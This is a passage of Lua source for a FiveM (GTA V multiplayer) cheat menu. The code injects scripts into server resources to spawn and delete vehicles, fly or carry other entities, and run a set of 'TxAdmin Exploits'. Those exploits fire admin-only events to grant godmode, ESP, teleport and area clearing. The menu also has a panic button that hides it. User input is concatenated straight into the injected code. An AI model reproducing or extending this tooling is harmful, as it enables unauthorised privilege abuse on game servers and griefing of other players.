        MachoMenuNotification("Safe Spawn", "Safe spawn enabled - checks for clear area")
    end,
    function()
        safeSpawnEnabled = false
        MachoMenuNotification("Safe Spawn", "Safe spawn disabled - spawns directly")
    end
)

-- Vehicle Spawner (Enhanced with Safe Spawn)
VehicleInputHandle = MachoMenuInputbox(Tab2Group1, "Vehicle Model", "adder")

-- Enhanced Vehicle Spawner using the RegisterCommand approach
MachoMenuButton(Tab2Group1, "Spawn Vehicle", function()
    local model = MachoMenuGetInputbox(VehicleInputHandle)
    if model and model ~= "" then
        -- Create the injection code without string.format to avoid formatting issues
        local injectionCode = [[
            local modelName = "]] .. model .. [["
            local modelHash = GetHashKey(modelName)
            local safeSpawn = ]] .. (safeSpawnEnabled and "true" or "false") .. [[
            
            if not IsModelInCdimage(modelHash) or not IsModelAVehicle(modelHash) then
                print("^1[GXVIN] Invalid vehicle model: " .. modelName .. "^0")
                return
            end
            
            -- Request model with timeout
            RequestModel(modelHash)
            local timeout = 8000
            local startTime = GetGameTimer()
            while not HasModelLoaded(modelHash) do
                Wait(50)
                if GetGameTimer() - startTime > timeout then
                    print("^1[GXVIN] Failed to load model: " .. modelName .. "^0")
                    return
                end
            end
            
            local playerPed = PlayerPedId()
            local coords = GetEntityCoords(playerPed)
            local heading = GetEntityHeading(playerPed)
            
            local spawnX, spawnY, spawnZ = coords.x, coords.y, coords.z
            
            if safeSpawn then
                -- Safe spawn: find clear area in front of player
                local forward = GetEntityForwardVector(playerPed)
                local testDistance = 5.0
                local maxAttempts = 10
                local foundClearSpot = false
                
                for i = 1, maxAttempts do
                    local testX = coords.x + (forward.x * testDistance)
                    local testY = coords.y + (forward.y * testDistance)
                    local testZ = coords.z
                    
                    -- Get ground Z coordinate
                    local groundFound, groundZ = GetGroundZFor_3dCoord(testX, testY, testZ + 5.0, false)
                    if groundFound then
                        testZ = groundZ + 1.0
                    end
                    
                    -- Check if area is clear
                    local clearRadius = 3.0
                    local vehiclesNearby = 0
                    
                    for _, veh in ipairs(GetGamePool("CVehicle")) do
                        if DoesEntityExist(veh) then
                            local vehCoords = GetEntityCoords(veh)
                            local distance = #(vec3(testX, testY, testZ) - vehCoords)
                            if distance < clearRadius then
                                vehiclesNearby = vehiclesNearby + 1
                            end
                        end
                    end
                    
                    if vehiclesNearby == 0 then
                        spawnX, spawnY, spawnZ = testX, testY, testZ
                        foundClearSpot = true
                        break
                    end
                    
                    -- Try different angle
                    testDistance = testDistance + 2.0
                    local angle = (i * 30) % 360
                    forward = vec3(math.cos(math.rad(angle)), math.sin(math.rad(angle)), 0.0)
                end
                
                if not foundClearSpot then
                    print("^3[VXR] Warning: Could not find clear spawn area, spawning anyway^0")
                    spawnX = coords.x + (GetEntityForwardVector(playerPed).x * 4.0)
                    spawnY = coords.y + (GetEntityForwardVector(playerPed).y * 4.0)
                    spawnZ = coords.z
                end
            else
                -- Direct spawn in front of player
                local forward = GetEntityForwardVector(playerPed)
                spawnX = coords.x + (forward.x * 4.0)
                spawnY = coords.y + (forward.y * 4.0)
                spawnZ = coords.z
            end
            
            -- Create vehicle
            local vehicle = CreateVehicle(modelHash, spawnX, spawnY, spawnZ, heading, true, false)
            
            -- Enhanced vehicle setup
            if DoesEntityExist(vehicle) then
                -- Wait for vehicle to fully initialize
                local setupTimeout = 0
                while not DoesEntityExist(vehicle) and setupTimeout < 100 do
                    Wait(10)
                    setupTimeout = setupTimeout + 1
                end
                
                if DoesEntityExist(vehicle) then
                    -- Comprehensive vehicle setup
                    SetVehicleOnGroundProperly(vehicle)
                    SetEntityAsMissionEntity(vehicle, true, true)
                    SetVehicleHasBeenOwnedByPlayer(vehicle, true)
                    SetVehicleNeedsToBeHotwired(vehicle, false)
                    SetVehicleEngineOn(vehicle, true, true, false)
                    SetVehicleEngineCanDegrade(vehicle, false)
                    SetVehicleDoorsLocked(vehicle, 1) -- Unlocked
                    
                    -- Set random license plate
                    local plates = {"ADAMSON", "HACK3R", "CH3AT3R", "M0DD3R", "1337PWN", "ADAMSON ON TOP!"}
                    SetVehicleNumberPlateText(vehicle, plates[math.random(#plates)])
                    
                    -- Put player in driver seat
                    TaskWarpPedIntoVehicle(playerPed, vehicle, -1)
                    
                    print("^2[ADAMSON] Successfully spawned: " .. modelName .. "^0")
                else
                    print("^1[ADAMSON] Failed to spawn vehicle: " .. modelName .. "^0")
                end
            else
                print("^1[ADAMSON] Vehicle creation failed: " .. modelName .. "^0")
            end
            
            -- Clean up model
            SetModelAsNoLongerNeeded(modelHash)
        ]]
        
        MachoInjectResource('any', injectionCode)
        MachoMenuNotification("Vehicle Spawner", "Spawning: " .. model)
    else
        MachoMenuNotification("Vehicle Spawner", "Please enter a vehicle model")
    end
end)

-- Delete Vehicle with Radius
DeleteRadiusHandle = MachoMenuSlider(Tab2Group1, "Delete Radius", 10, 5, 100, "m", 0, function(value)
    -- Slider callback
end)

MachoMenuButton(Tab2Group1, "Delete Vehicles", function()
    local radius = MachoMenuSlider(DeleteRadiusHandle) or 10
    
    MachoInjectResource('any', [[
        local playerPed = PlayerPedId()
        local playerCoords = GetEntityCoords(playerPed)
        local deletedCount = 0
        local radius = ]] .. radius .. [[

        for _, veh in ipairs(GetGamePool("CVehicle")) do
            if DoesEntityExist(veh) then
                local driver = GetPedInVehicleSeat(veh, -1)
                if not IsPedAPlayer(driver) then
                    local vehCoords = GetEntityCoords(veh)
                    local distance = #(playerCoords - vehCoords)
                    if distance <= radius then
                        DeleteEntity(veh)
                        deletedCount = deletedCount + 1
                    end
                end
            end
        end

        print("^2[ADAMSON DELETE VEHICLES] SUCCESS: Deleted " .. deletedCount .. " vehicles in " .. radius .. "m^0")
    ]])
    
    MachoMenuNotification("Delete Vehicles", "Deleted vehicles in " .. radius .. "m radius")
end)

MachoMenuButton(Tab2Group1, "Repair Vehicle", function()
    local Vehicle_Repair_Function = [[
        local vehicle = GetVehiclePedIsIn(PlayerPedId(), false)
        if vehicle and vehicle ~= 0 then
            SetVehicleFixed(vehicle)
            SetVehicleDirtLevel(vehicle, 0.0)
            TriggerEvent(']] ..Notification_Event.. [[', {type = 'success', msg = 'Vehicle Repaired!'})
        else
            TriggerEvent(']] ..Notification_Event.. [[', {type = 'error', msg = 'You are not in a vehicle.'})
        end
    ]]
    MachoInjectResource('any', Vehicle_Repair_Function)
end)

local selectedFlip = "Front Flip"
local function FlipVehicle(direction)
    local ped = PlayerPedId()
    local vehicle = GetVehiclePedIsIn(ped, false)
    if vehicle and vehicle ~= 0 then
        local upForce = 10.5
        local rotForce = 10.0
        if direction == "Front Flip" then
            ApplyForceToEntity(vehicle, 1, 0.0, 0.0, 12.0, 0.0, -10.0, 0.0, 0, false, true, true, false, true)
        elseif direction == "Back Flip" then
            ApplyForceToEntity(vehicle, 1, 0.0, 0.0, 13.0, 0.0, 10.0, 0.0, 0, false, true, true, false, true)
        elseif direction == "Left Flip" then
            ApplyForceToEntity(vehicle, 1, 0.0, 0.0, upForce, rotForce, 0.0, 0.0, 0, false, true, true, false, true)
        elseif direction == "Right Flip" then
            ApplyForceToEntity(vehicle, 1, 0.0, 0.0, upForce, -rotForce, 0.0, 0.0, 0, false, true, true, false, true)
        end
    else
        TriggerEvent(Notification_Event, {type = 'success', msg = 'You must be in a vehicle to flip it!'})
    end
end

MachoMenuDropDown(Tab2Group1, "Flip Direction", function(selection)
    if selection == 0 then
        selectedFlip = 'Front Flip'
    elseif selection == 1 then
        selectedFlip = 'Back Flip'
    elseif selection == 2 then
        selectedFlip = 'Left Flip'
    elseif selection == 3 then
        selectedFlip = 'Right Flip'
    end
end, "Front Flip", "Back Flip", "Left Flip", "Right Flip")

MachoMenuButton(Tab2Group1, "Flip Vehicle", function()
    FlipVehicle(selectedFlip)
end)

local vehicleSounds = {"DUBSTA", "COQUETTE", "ELECTRIC", "ADDER", "BISON", "HOTKNIFE", "JESTER", "RAPID", "XA21", "NERO 2", "STRETCH", "BTYPE 2", "BLAZER 4", "COMET 2", "WINDSOR", "DEFAULT"}
local selectedSound = "DUBSTA"
MachoMenuDropDown(Tab2Group1, "Engine Sound", function(selection)
    selectedSound = vehicleSounds[selection + 1]
end, table.unpack(vehicleSounds))

MachoMenuButton(Tab2Group1, "Change Vehicle Sound", function()
    local ped = PlayerPedId()
    local vehicle = GetVehiclePedIsIn(ped, false)
    if vehicle and vehicle ~= 0 then
        ForceVehicleEngineAudio(vehicle, selectedSound)
        TriggerEvent(Notification_Event, {type = 'success', msg = 'Successfully change vehicle engine sound to '..selectedSound})
    else
        TriggerEvent(Notification_Event, {type = 'error', msg = 'You must be in a vehicle!'})
    end
end)

-- Add this toggle button to control all TxAdmin Exploits
local txAdminExploitsEnabled = false

MachoMenuCheckbox(Tab1Group2, "Enable TxAdmin Exploits",
    function()
        txAdminExploitsEnabled = true
        TriggerEvent(Notification_Event, {type = 'success', msg = 'TxAdmin Exploits Enabled'})
    end,
    function()
        txAdminExploitsEnabled = false
        TriggerEvent(Notification_Event, {type = 'error', msg = 'TxAdmin Exploits Disabled'})
    end
)

-- Example usage for each TxAdmin exploit button:
local esp_toggle = false
MachoMenuButton(Tab1Group2, "Show Player ESP", function()
    if not txAdminExploitsEnabled then
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Enable TxAdmin Exploits first!'})
        return
    end
    esp_toggle = not esp_toggle
    MachoInjectResource('any', [[TriggerEvent('txsb:showPlayerIDs', ]] .. tostring(esp_toggle) .. [[)]])
    if esp_toggle then
        TriggerEvent(Notification_Event, {type = 'success', msg = 'You have enabled TxAdmin ESP.'})
    else
        TriggerEvent(Notification_Event, {type = 'error', msg = 'You have disabled TxAdmin ESP.'})
    end
end)

MachoMenuButton(Tab1Group2, "GodMode (Risk)", function()
    if not txAdminExploitsEnabled then
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Enable TxAdmin Exploits first!'})
        return
    end
    MachoInjectResource('any', [[TriggerEvent('txsb:setPlayerMode', "godmode", true)]])
    TriggerEvent(Notification_Event, {type = 'success', msg = 'You have enabled TxAdmin Godmode.'})
end)

MachoMenuButton(Tab1Group2, "Heal Me", function()
    if not txAdminExploitsEnabled then
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Enable TxAdmin Exploits first!'})
        return
    end
    MachoInjectResource('any', [[TriggerEvent('txsb:heal')]])
    TriggerEvent(Notification_Event, {type = 'success', msg = 'You have been healed.'})
end)

MachoMenuButton(Tab1Group2, "Teleport to Waypoint", function()
    if not txAdminExploitsEnabled then
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Enable TxAdmin Exploits first!'})
        return
    end
    MachoInjectResource('any', [[TriggerEvent('txcl:tpToWaypoint')]])
    TriggerEvent(Notification_Event, {type = 'success', msg = 'Successfully teleported to waypoint'})
end)

Clear_Area_Input = MachoMenuInputbox(Tab1Group2, "Area Radius", 'D R: 300.0')
MachoMenuButton(Tab1Group2, "Clear Area", function()
    if not txAdminExploitsEnabled then
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Enable TxAdmin Exploits first!'})
        return
    end
    local Input_Event = MachoMenuGetInputbox(Clear_Area_Input)
    local Clear_Area_Functions = [[TriggerEvent('txcl:clearArea',']] ..Input_Event.. [[')]]
    MachoInjectResource('any', Clear_Area_Functions)
    TriggerEvent(Notification_Event, {type = 'success', msg = 'Successfully cleared area'})
end)

Teleport_To_Coords_Input = MachoMenuInputbox(Tab1Group2, "Coords", "Example: x, y, z")
MachoMenuButton(Tab1Group2, "Teleport to Coords", function()
    if not txAdminExploitsEnabled then
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Enable TxAdmin Exploits first!'})
        return
    end
    local Input_Event = MachoMenuGetInputbox(Teleport_To_Coords_Input)
    local x, y, z = string.match(Input_Event, "([%d%.%-]+)[%s,]+([%d%.%-]+)[%s,]+([%d%.%-]+)")
    if x and y and z then
        x, y, z = tonumber(x), tonumber(y), tonumber(z)
        local Teleport_To_Coords_Functions = string.format("TriggerEvent('txcl:tpToCoords', %s, %s, %s)", x, y, z)
        MachoInjectResource('any', Teleport_To_Coords_Functions)
        TriggerEvent(Notification_Event, {type = 'success', msg = 'Successfully teleported to coordinates'})
    else
        TriggerEvent(Notification_Event, {type = 'error', msg = 'Invalid coordinates format! Use: x, y, z'})
    end
end)

-- Settings Section
local HueValue = 0
local function HSVToRGB(h)
    local s, v = 1, 1
    local c = v * s
    local x = c * (1 - math.abs((h / 60) % 2 - 1))
    local m = v - c
    local r, g, b = 0, 0, 0
    if h < 60 then r, g, b = c, x, 0
    elseif h < 120 then r, g, b = x, c, 0
    elseif h < 180 then r, g, b = 0, c, x
    elseif h < 240 then r, g, b = 0, x, c
    elseif h < 300 then r, g, b = x, 0, c
    else r, g, b = c, 0, x end
    return math.floor((r + m) * 255), math.floor((g + m) * 255), math.floor((b + m) * 255)
end

MachoMenuSlider(Tab3Group3, "Set Menu Color", HueValue, 0, 360, "°", 0, function(val)
    HueValue = math.floor(val)
    local r, g, b = HSVToRGB(HueValue)
    MachoMenuSetAccent(TabbedWindow, r, g, b)
    TriggerEvent(Notification_Event, { type = 'inform', msg = string.format("Menu color set to RGB(%d, %d, %d)", r, g, b)})
end)

local keyMap = {
    ["f1"] = 0x70, ["f2"] = 0x71, ["f3"] = 0x72, ["f4"] = 0x73,
    ["f5"] = 0x74, ["f6"] = 0x75, ["f7"] = 0x76, ["f8"] = 0x77,
    ["f9"] = 0x78, ["f10"] = 0x79, ["f11"] = 0x7A, ["f12"] = 0x7B,
    ["0"] = 0x30, ["1"] = 0x31, ["2"] = 0x32, ["3"] = 0x33,
    ["4"] = 0x34, ["5"] = 0x35, ["6"] = 0x36, ["7"] = 0x37,
    ["8"] = 0x38, ["9"] = 0x39, ["a"] = 0x41, ["b"] = 0x42, 
    ["c"] = 0x43, ["d"] = 0x44, ["e"] = 0x45, ["f"] = 0x46, 
    ["g"] = 0x47, ["h"] = 0x48, ["i"] = 0x49, ["j"] = 0x4A, 
    ["k"] = 0x4B, ["l"] = 0x4C,
    ["m"] = 0x4D, ["n"] = 0x4E, ["o"] = 0x4F, ["p"] = 0x50,
    ["q"] = 0x51, ["r"] = 0x52, ["s"] = 0x53, ["t"] = 0x54,
    ["u"] = 0x55, ["v"] = 0x56, ["w"] = 0x57, ["x"] = 0x58,
    ["y"] = 0x59, ["z"] = 0x5A,
    ["enter"] = 0x0D, ["escape"] = 0x1B, ["backspace"] = 0x08,
    ["tab"] = 0x09, ["space"] = 0x20, ["capslock"] = 0x14,
    ["lshift"] = 0xA0, ["rshift"] = 0xA1,
    ["lctrl"] = 0xA2, ["rctrl"] = 0xA3,
    ["lalt"] = 0xA4, ["ralt"] = 0xA5,
    ["insert"] = 0x2D, ["delete"] = 0x2E,
    ["home"] = 0x24, ["end"] = 0x23,
    ["pageup"] = 0x21, ["pagedown"] = 0x22,
    ["up"] = 0x26, ["down"] = 0x28,
    ["left"] = 0x25, ["right"] = 0x27,
    ["printscreen"] = 0x2C, ["scrolllock"] = 0x91, ["pause"] = 0x13,
    ["numpad0"] = 0x60, ["numpad1"] = 0x61, ["numpad2"] = 0x62,
    ["numpad3"] = 0x63, ["numpad4"] = 0x64, ["numpad5"] = 0x65,
    ["numpad6"] = 0x66, ["numpad7"] = 0x67, ["numpad8"] = 0x68,
    ["numpad9"] = 0x69, ["decimal"] = 0x6E, ["add"] = 0x6B,
    ["subtract"] = 0x6D, ["multiply"] = 0x6A, ["divide"] = 0x6F
}

-- Rainbow Menu Accent Feature
local menuRainbowEnabled = false
function MenuRainbowLoop()
    CreateThread(function()
        while menuRainbowEnabled do
            local r = math.random(0, 255)
            local g = math.random(0, 255)
            local b = math.random(0, 255)
            MachoMenuSetAccent(TabbedWindow, r, g, b)
            Wait(100)
        end
    end)
end


MachoMenuCheckbox(Tab3Group3, "Rainbow Menu Color",
    function() menuRainbowEnabled = true MenuRainbowLoop() end,
    function() menuRainbowEnabled = false MachoMenuSetAccent(TabbedWindow, 255, 255, 255) end
)

Keybind_Input = MachoMenuInputbox(Tab3Group3, "Keybind", 'EX: +')
MachoMenuButton(Tab3Group3, "Set Menu Keybind", function()
    local Input_Event = MachoMenuGetInputbox(Keybind_Input)
    local keycode = nil
    if Input_Event ~= nil and Input_Event ~= '' then
        local lowered = string.lower(Input_Event)
        keycode = keyMap[lowered]
        if not keycode then
            local num = tonumber(Input_Event)
            if num ~= nil then
                keycode = num
            end
        end
    end

    if not keycode then TriggerEvent(Notification_Event, {type = 'error', msg = "Invalid or empty key input. Using default key: +"}) print("[^3Vxr^0] ^1Invalid or empty key input. Using default key: +") keycode = 0xBB end
    MachoMenuSetKeybind(TabbedWindow, keycode)
end)

MachoMenuButton(Tab2Group3, "FPS Boost", function()
    local ped = PlayerPedId()
    SetTimecycleModifier('yell_tunnel_nodirect')
    ClearAllBrokenGlass()
    ClearAllHelpMessages()
    LeaderboardsReadClearAll()
    ClearBrief()
    ClearGpsFlags()
    ClearPrints()
    ClearSmallPrints()
    ClearReplayStats()
    LeaderboardsClearCacheData()
    ClearFocus()
    ClearHdArea()
    ClearPedBloodDamage(ped)
    ClearPedWetness(ped)
    ClearPedEnvDirt(ped)
    ResetPedVisibleDamage(ped)
    ClearOverrideWeather()
    DisableScreenblurFade()
    SetRainLevel(0.0)
    SetWindSpeed(0.0)
end)

local Weather_Input = MachoMenuInputbox(Tab3Group3, "Weather Type", "e.g. CLEAR")

MachoMenuButton(Tab2Group3, "Change Weather", function()
    local input = MachoMenuGetInputbox(Weather_Input)

    if input and input ~= "" then
        local weatherType = string.upper(input)
        local validWeatherTypes = {
            CLEAR = true, RAIN = true, FOGGY = true, EXTRASUNNY = true,
            CLOUDS = true, SMOG = true, OVERCAST = true, THUNDER = true,
            CLEARING = true, NEUTRAL = true, SNOW = true, BLIZZARD = true,
            SNOWLIGHT = true, XMAS = true, HALLOWEEN = true
        }

        if validWeatherTypes[weatherType] then
            ClearWeatherTypePersist()
            SetWeatherTypeOvertimePersist(weatherType, 15.0)
            SetWeatherTypeNowPersist(weatherType)
            SetWeatherTypeNow(weatherType)
            SetOverrideWeather(weatherType)
            TriggerEvent(Notification_Event, {type = 'success', msg = "Weather changed to: " .. weatherType})
        else
            TriggerEvent(Notification_Event, {type = 'error', msg = "Invalid weather type entered: " .. weatherType})
        end
    else
        TriggerEvent(Notification_Event, {type = 'error', msg = "No weather type entered."})
    end
end)

local selectedHour = 12
local selectedMinute = 0

MachoMenuSlider(Tab3Group3, "Hour", 12, 0, 23, "", 0, function(val)
    selectedHour = math.floor(val)
    print("Selected Hour updated to:", selectedHour)
end)

MachoMenuSlider(Tab3Group3, "Minutes", 0, 0, 59, "", 0, function(val)
    selectedMinute = math.floor(val)
    print("Selected Minute updated to:", selectedMinute)
end)

MachoMenuButton(Tab3Group3, "Change Time", function()
    print("Changing time to:", selectedHour, selectedMinute)
    MachoInjectResource(resource_selected, [[
        PauseClock(true)
        CreateThread(function()
            while true do
                NetworkOverrideClockTime(]] ..selectedHour.. [[, ]] ..selectedMinute..[[, 0)
                Wait(10)
            end
        end)
    ]])
    local formattedMinute = string.format("%02d", selectedMinute)
    TriggerEvent(Notification_Event, {type = 'success', msg = "Time changed to: " .. selectedHour .. ":" .. formattedMinute})
end)

MachoMenuButton(Tab3Group3, "Panic Button (Exit Menu)", function()
    MachoMenuDestroy(TabbedWindow)
end)

-- Trolls Section
Slide = false
Slide_Thread = nil
MachoMenuCheckbox(Tab1Group1, "Slide", 
    function()
        TriggerEvent(Notification_Event, {type = 'inform', msg = "Press [G] to start sliding"})
        Slide = true
        Slide_Thread = CreateThread(function()
            local sliding = false
            local slideDuration = 1000 -- slide lasts 1 second
            local slideSpeed = 1.0
            while Slide do
                Wait(0)
                if IsControlJustPressed(0, 47) and not sliding then
                    sliding = true
                    local playerPed = PlayerPedId()
                    RequestAnimDict("missheistfbi3b_ig6_v2")
                    while not HasAnimDictLoaded("missheistfbi3b_ig6_v2") do Wait(10) end
                    TaskPlayAnim(playerPed, "missheistfbi3b_ig6_v2", "rubble_slide_gunman", 8.0, -8.0, slideDuration, 1, 0, false, false, false)
                    local camRot = GetGameplayCamRot(2)
                    local heading = camRot.z
                    SetEntityHeading(playerPed, heading)
                    local headingRad = math.rad(heading)
                    local dirX = -math.sin(headingRad)
                    local dirY = math.cos(headingRad)
                    ApplyForceToEntityCenterOfMass(playerPed, 1, dirX * slideSpeed, dirY * slideSpeed, 0.0, true, true, true, true)
                    local slideStart = GetGameTimer()
                    while GetGameTimer() - slideStart < slideDuration do
                        Wait(0)
                        local playerPed = PlayerPedId()
                        local camRot = GetGameplayCamRot(2)
                        local heading = camRot.z
                        SetEntityHeading(playerPed, heading)
                        local headingRad = math.rad(heading)
                        local dirX = -math.sin(headingRad)
                        local dirY = math.cos(headingRad)
                        ApplyForceToEntityCenterOfMass(playerPed, 1, dirX * slideSpeed, dirY * slideSpeed, 0.0, true, true, true, true)
                    end
                    ClearPedTasks(playerPed)
                    sliding = false
                end
            end
        end)        
    end,
function() Slide = false if Slide_Thread then TerminateThread(Slide_Thread) Slide_Thread = nil end end)

local vehiclePunchEnabled = false
local punchCooldown = 1000
local lastPunchTime = 0
local punchDistance = 5.0
local punchDelay = 100
local forceMultiplier = 100.0
local verticalBoost = 2.0

function ToggleVehiclePunch(enable)
    vehiclePunchEnabled = enable
end

CreateThread(function()
    while true do
        Wait(0)
        if vehiclePunchEnabled then
            local playerPed = PlayerPedId()
            if IsPedInMeleeCombat(playerPed) then
                local currentTime = GetGameTimer()
                if currentTime - lastPunchTime > punchCooldown then
                    local playerCoords = GetEntityCoords(playerPed)
                    local vehicles = GetGamePool('CVehicle')
                    for _, vehicle in ipairs(vehicles) do
                        local vehCoords = GetEntityCoords(vehicle)
                        local dist = #(playerCoords - vehCoords)
                        if dist < punchDistance then
                            lastPunchTime = currentTime
                            CreateThread(function()
                                Wait(punchDelay)
                                local direction = vehCoords - playerCoords
                                local norm = direction / #(direction + vector3(0.01, 0.01, 0.01))
                                ApplyForceToEntity(vehicle, 1, norm.x * forceMultiplier, norm.y * forceMultiplier, verticalBoost, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
                                SetEntityInvincible(playerPed, true)
                                Wait(200)
                                SetEntityInvincible(playerPed, false)
                            end)
                            break
                        end
                    end
                end
            end
        end
    end
end)

MachoMenuCheckbox(Tab1Group1, "SuperPunch (Vehicle)", 
    function() ToggleVehiclePunch(true) end,
    function() ToggleVehiclePunch(false)
end)

local selectedVehicle = nil
local isVehicleFlying = false
local Control_Vehicle_Thread = nil
local Control_Vehicle = false

function IsEntityPositionFrozen(entity) return not IsEntityAMissionEntity(entity) or GetEntitySpeed(entity) == 0.0 end
function ToggleFreezeVehicle(vehicle)
    if vehicle and DoesEntityExist(vehicle) then
        local isFrozen = IsEntityPositionFrozen(vehicle)
        FreezeEntityPosition(vehicle, not isFrozen)
        if not isFrozen then
            TriggerEvent(Notification_Event, {type = 'success', msg = 'Vehicle Frozen.'})
        else
            TriggerEvent(Notification_Event, {type = 'error', msg = 'Vehicle Unfrozen.'})
        end
    else
        TriggerEvent(Notification_Event, {type = 'error', msg = 'No vehicle selected'})
    end
end

function DrawVehicleOutline(vehicle)
    if vehicle and DoesEntityExist(vehicle) then
        SetEntityDrawOutline(vehicle, true)
        SetEntityDrawOutlineColor(88, 57, 59, 255)
    end
end

function GetClosestVehicle()
    local playerPed = PlayerPedId()
    local playerCoords = GetEntityCoords(playerPed)
    local closestVehicle = nil
    local closestDistance = 10.0
    for vehicle in EnumerateVehicles() do
        local vehicleCoords = GetEntityCoords(vehicle)
        local distance = #(playerCoords - vehicleCoords)
        if distance < closestDistance then
            closestVehicle = vehicle
            closestDistance = distance
        end
    end
    return closestVehicle
end

function EnumerateVehicles() return coroutine.wrap(function() local vehiclePool = GetGamePool('CVehicle') for i = 1, #vehiclePool do coroutine.yield(vehiclePool[i]) end end) end

MachoMenuCheckbox(Tab2Group1, "Control Vehicles", 
    function()
        print('[^3Vxr^0] ^3Press [^1Y^3] Select a vehicle to control.')
        print('[^3Vxr^0] ^3Press [^1G^3] Fly the vehicle.')
        print('[^3Vxr^0] ^3Press [^1L^3] Freeze/unfreeze the vehicle.')
        TriggerEvent(Notification_Event, {type = 'inform', msg = "Press [Y] Select a vehicle to control. | [G] Fly the vehicle. | [L] Freeze/unfreeze the vehicle"})
        Control_Vehicle = true
        Control_Vehicle_Thread = CreateThread(function()
            while Control_Vehicle do
                Wait(0)
                if IsControlJustPressed(0, 182) then ToggleFreezeVehicle(selectedVehicle) end
                if IsControlJustPressed(0, 246) then
                    if selectedVehicle and DoesEntityExist(selectedVehicle) then SetEntityDrawOutline(selectedVehicle, false) end
                    selectedVehicle = GetClosestVehicle()
                    if selectedVehicle then TriggerEvent(Notification_Event, {type = 'inform', msg = "Successfully Selected Vehicle!"}) end
                end
        
                if selectedVehicle and DoesEntityExist(selectedVehicle) then
                    DrawVehicleOutline(selectedVehicle)
                    if IsControlPressed(0, 47) then
                        if not isVehicleFlying then isVehicleFlying = true SetEntityHasGravity(selectedVehicle, false) end
                        local camRot = GetGameplayCamRot(2)
                        local propulsionSpeed = 50.0
                        local dirX = -math.sin(math.rad(camRot.z)) * math.cos(math.rad(camRot.x))
                        local dirY = math.cos(math.rad(camRot.z)) * math.cos(math.rad(camRot.x))
                        local dirZ = math.sin(math.rad(camRot.x))
                        SetEntityVelocity(selectedVehicle, dirX * propulsionSpeed, dirY * propulsionSpeed, dirZ * propulsionSpeed)
                    else
                        if isVehicleFlying then isVehicleFlying = false SetEntityHasGravity(selectedVehicle, true) end
                    end
                end
            end
        end)
    end,
function() Control_Vehicle = false if Control_Vehicle_Thread then TerminateThread(Control_Vehicle_Thread) Control_Vehicle_Thread = nil end end)

local holdingEntity = false
local holdingCarEntity = false
local holdingPed = false
local heldEntity = nil
local entityType = nil
local Carry_Vehicle_Objects_Thread = nil
local Carry_Vehicle_Objects = false
local lastOutlinedEntity = nil

function RotationToDirection(rotation)
    local adjustedRotation = vector3(
        math.rad(rotation.x),
        math.rad(rotation.y),
        math.rad(rotation.z)
    )
    local direction = vector3(
        -math.sin(adjustedRotation.z) * math.abs(math.cos(adjustedRotation.x)),
        math.cos(adjustedRotation.z) * math.abs(math.cos(adjustedRotation.x)),
        math.sin(adjustedRotation.x)
    )
    return direction
end

function DrawText3Ds(x, y, z, text)
    local onScreen, _x, _y = World3dToScreen2d(x, y, z)
    local px, py, pz = table.unpack(GetGameplayCamCoords())
    local scale = (1 / GetDistanceBetweenCoords(px, py, pz, x, y, z, true)) * 2
    local fov = (1 / GetGameplayCamFov()) * 100
    scale = scale * fov

    if onScreen then
        SetTextScale(0.0 * scale, 0.35 * scale)
        SetTextFont(0)
        SetTextProportional(1)
        SetTextColour(255, 255, 255, 215)
        SetTextDropshadow(0, 0, 0, 0, 155)
        SetTextEdge(2, 0, 0, 0, 150)
        SetTextDropShadow()
        SetTextOutline()
        SetTextEntry("STRING")
        SetTextCentre(true)
        AddTextComponentString(text)
        DrawText(_x, _y)
    end
end

function DrawEntityOutline(entity)
    if entity and DoesEntityExist(entity) then
        SetEntityDrawOutline(entity, true)
        SetEntityDrawOutlineColor(88, 57, 59, 255)
    end
end

function RemoveEntityOutline(entity)
    if entity and DoesEntityExist(entity) then
        SetEntityDrawOutline(entity, false)
    end
end

CreateThread(function()
    while true do
        Wait(0)
        if Carry_Vehicle_Objects then
            local playerPed = PlayerPedId()
            if holdingEntity and heldEntity then
                if holdingCarEntity then
                    if not IsEntityPlayingAnim(playerPed, 'missminuteman_1ig_2', 'handsup_base', 3) then
                        RequestAnimDict('missminuteman_1ig_2')
                        while not HasAnimDictLoaded('missminuteman_1ig_2') do Wait(10) end
                        TaskPlayAnim(playerPed, 'missminuteman_1ig_2', 'handsup_base', 8.0, -8.0, -1, 50, 0, false, false, false)
                    end
                elseif holdingPed or not holdingCarEntity then
                    if not IsEntityPlayingAnim(playerPed, 'missminuteman_1ig_2', 'handsup_base', 3) then
                        RequestAnimDict('missminuteman_1ig_2')
                        while not HasAnimDictLoaded('missminuteman_1ig_2') do Wait(10) end
                        TaskPlayAnim(playerPed, 'missminuteman_1ig_2', 'handsup_base', 8.0, -8.0, -1, 50, 0, false, false, false)
                    end
                end
                if not IsEntityAttached(heldEntity) or not DoesEntityExist(heldEntity) then
                    holdingEntity = false
                    holdingCarEntity = false
                    holdingPed = false
                    heldEntity = nil
                end
            end
        end
    end
end)

MachoMenuCheckbox(Tab2Group2, "Carry Vehicles/Objects",
    function()
        Carry_Vehicle_Objects = true
        print('[^3Vxr^0] ^3Press [^1Y^3] to pick up/throw entity.')
        print('[^3Vxr^0] ^3Press [^1U^3] to attach carried ped to another ped.')
        TriggerEvent(Notification_Event, {type = 'inform', msg = 'Press [Y] to pick up/throw entity. | Press [U] to attach carried ped to another ped.'})
        Carry_Vehicle_Objects_Thread = CreateThread(function()
            while Carry_Vehicle_Objects do
                Wait(0)
                local playerPed = PlayerPedId()
                local camPos = GetGameplayCamCoord()
                local camRot = GetGameplayCamRot(2)
                local direction = RotationToDirection(camRot)
                local distance = 10.0
                local dest = vector3(
                    camPos.x + direction.x * distance,
                    camPos.y + direction.y * distance,
                    camPos.z + direction.z * distance
                )

                local rayHandle = StartShapeTestRay(camPos.x, camPos.y, camPos.z, dest.x, dest.y, dest.z, -1, playerPed, 0)
                local retval, hit, _, _, entityHit = GetShapeTestResult(rayHandle)
                local validTarget = false

                if entityHit ~= 0 and retval == 2 then
                    entityType = GetEntityType(entityHit)
                    if entityType == 1 or entityType == 2 or entityType == 3 then
                        local entityCoords = GetEntityCoords(entityHit)
                        local playerCoords = GetEntityCoords(playerPed)
                        local distCheck = #(playerCoords - entityCoords)
                        if distCheck < 10.0 then
                            DrawEntityOutline(entityHit)
